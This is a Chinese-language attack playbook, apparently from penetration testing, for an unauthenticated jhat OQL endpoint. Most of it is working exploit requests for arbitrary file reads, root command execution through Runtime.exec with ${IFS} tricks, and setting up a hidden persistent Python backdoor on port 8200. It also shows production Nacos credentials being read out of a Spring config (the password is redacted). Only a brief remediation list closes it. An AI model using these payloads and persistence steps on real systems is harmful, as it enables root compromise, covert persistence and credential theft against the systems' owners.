jhat 的 /oql/ 接口默认无认证，OQL 允许 `new` 任意 Java 对象并调用静态方法。jhat 正常是「只读堆分析」，但 OQL 的 `new` 能力把它变成了任意代码执行面。

## 0. 前置与侦察
- 找到 7011（`jhat`，JDK 内置，启动后常见 `LISTEN [::]:7011`）。
- 确认进程身份：`ps -o user,pid,cmd -p <pid>` —— 实测为 root 时整条链价值最高（宿主 root）。
- 7011 常被 firewalld 限制为不可公网直连，起点可以是：本机低权 shell、同机 SSRF、被攻陷的同网段容器。

## 1. 无认证探活 / 任意文件读
GET /oql/?query=select new java.io.File("/etc/hostname").exists()
→ 表格 <td>true</td>

GET /oql/?query=select new java.lang.String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/etc/hostname")))
→ mgtec-test02（hostname，证实任意文件读）

GET /oql/?query=select java.util.Arrays.toString(new java.io.File("/root").list())
→ 目录枚举（root 跑时可读 /root，直接拿到配置目录名与 jar 路径）

## 2. 命令执行（关键升级）
GET /oql/?query=select java.lang.Runtime.getRuntime().exec("sh -c id>/tmp/jhat_out")
响应：<table border='1'><tr><td>java.lang.UNIXProcess@2b4888c1</td></tr></table>
回读：Files.readAllBytes("/tmp/jhat_out") → `uid=0(root) gid=0(root) groups=0(root) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023`

判据：exec 返回 UNIXProcess + 输出 uid=0 → root 命令执行成立。

### Runtime.exec 分词坑（必须掌握）
`Runtime.exec(String)` 按空白分词后直接 execvp，**不经过 shell**，管道/重定向/变量展开全部失效。正确姿势：
- 用 `sh -c <单个无空格 token>`；
- token 内部空格用 `${IFS}` 代替；
- 多参数命令（sed/awk）参数放单引号里，如 `sed${IFS}'s/a/b/;s#c#d#'${IFS}file>out`；
- 重定向符号 `>/tmp/x 2>&1 </dev/null &` 不需要空格，可直接拼接。

## 3. 落地独立持久入口（全程经 jhat exec）
1) 复制/改造已有 pycmd 模板（改端口与路径 token）：
   query=select java.lang.Runtime.getRuntime().exec("sh -c sed${IFS}'s/8888/8200/;s#/x9f3k2q7z.py#/k2m8x1q4z.py#'${IFS}/tmp/.h/pycmd_shell.py>/tmp/.h/p2.py")
   → /tmp/.h/p2.py 属主 root
2) 后台拉起：
   query=select java.lang.Runtime.getRuntime().exec("sh -c setsid${IFS}nohup${IFS}python3${IFS}/tmp/.h/p2.py>/tmp/.h/p2.log${IFS}2>&1</dev/null&")
   → 本机 `ss -lntp` 见 `LISTEN *:8200 users:(("python3",pid=30316))`
3) 平台侧外部验证（目标 firewalld 白名单需含该端口）：
   curl http://<target>:8200/<token>.py → HTTP 200 PYCMD_ALIVE
4) register_session(url=http://<target>:8200/<token>.py) → session_exec `id` → uid=0(root)

要点：自己起的进程继承 jhat 的 root 身份，因此入口天然是 root；端口选择要避开 firewalld 白名单外的端口，或改用已有放通端口。

## 4. 同原语读取 jhat 进程可读的敏感配置
GET /oql/?query=select new java.lang.String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/root/<app>/jar/BOOT-INF/classes/bootstrap-prod.yml")))
实测回显明文 Spring Cloud Nacos 配置：
  spring.cloud.nacos.server-addr: <NACOS_HOST>:8848
  username: nacos
  password: <REDACTED>（原值为 20 位随机串，已脱敏）
  group / namespace: MERCHANT-ADMIN、NEW-PAY-MIDDLE
→ 生产配置凭据泄露（读取侧）；能否登录需另行验证，不要当成已验证结论。

## 5. 坑 / 失败原因
- **POST 到 /oql/ 不生效**：会被当成非查询请求，回 `Query 'OST' not implemented`。必须 `GET` + `query` 参数（curl 用 `-G --data-urlencode`）。
- 响应是 HTML 表格，结果看 `<table border='1'>` 内单元格；无结果表头仍 200，别误判。
- 命令含未转义空白 → execvp 拆错参数，表现为「什么都没发生」。
- 7011 被拦且起点不在本机 → 先找同机 SSRF / 容器侧访问。
- jhat 以低权用户跑时同样可 RCE，但只是该用户权限；此时价值转向「读该用户可读的配置 + 本地提权前的立足点」。

## 6. 修复建议
停用 jhat 或绑定 127.0.0.1、不以 root 运行、清理堆快照（.hprof）与代码目录中的明文凭据、轮换 Nacos/DB/Redis 口令、补齐本机访问控制（任何本机进程都能打 7011 就是权限边界失守）。